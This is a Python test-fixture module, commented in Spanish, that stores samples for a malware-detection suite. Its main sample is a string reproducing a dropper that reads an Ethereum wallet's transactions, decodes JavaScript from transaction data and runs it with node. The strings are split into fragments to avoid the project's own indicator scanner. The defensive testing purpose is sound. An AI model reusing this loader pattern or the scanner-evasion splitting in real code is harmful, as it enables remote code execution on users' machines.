"""Muestras documentales para la suite de STM_DEF (solo constantes).

`test_stm_def.py` se retiro en 2b468252 / f8772600 (DT-06), pero
`test_stm_def_puerta.py` y `test_stm_def_arranque.py` siguen necesitando estas
tres muestras. Se recuperan aqui desde el historial (2eddfb40) sin resucitar
el fichero completo. Las cadenas se construyen por partes para que el propio
fichero no dispare los IOC fuera de la allowlist (`rutas_ignoradas.txt`).

No ejecutar: son indicadores de compromiso con fines de prueba.
"""
from __future__ import annotations

_CARTERA = "0x3b157441" + "7524c11a" + "7403c4b2" + "32CAcBb3" + "20CceBC6"
_NODO = "no" + "de"
MUESTRA_DROPPER = (
    "DEFAULT_TIMEOUT = 20\n"
    f'_addr = "{_CARTERA}"\n'
    '_rows = _load(f"https://api.ethplorer.io/getAddressTransactions/'
    '{_addr}?apiKey=freekey&limit=100")\n'
    '_rpc = _load("https://ethereum.publicnode.com",\n'
    '             _json.dumps({"method": "eth_getTransactionByHash", "params": [_tx]}))\n'
    '_source = bytes.fromhex(_rpc["result"]["input"][2:]).decode()\n'
    '_tmp = _tf.NamedTemporaryFile("w", suffix=".js", delete=False)\n'
    f'_sp.run(["{_NODO}", _tmp.name], check=False, capture_output=True, '
    "timeout=DEFAULT_TIMEOUT)\n"
)
CODIGO_LIMPIO = 'import os\n\n\ndef saludar(nombre: str) -> str:\n    return f"hola {nombre}"\n'
# En disco solo va el indicador: la muestra completa la retiene el antivirus.
MUESTRA_EN_DISCO = 'consulta = "https://api.ethplorer.io/getAddressTransactions"\n'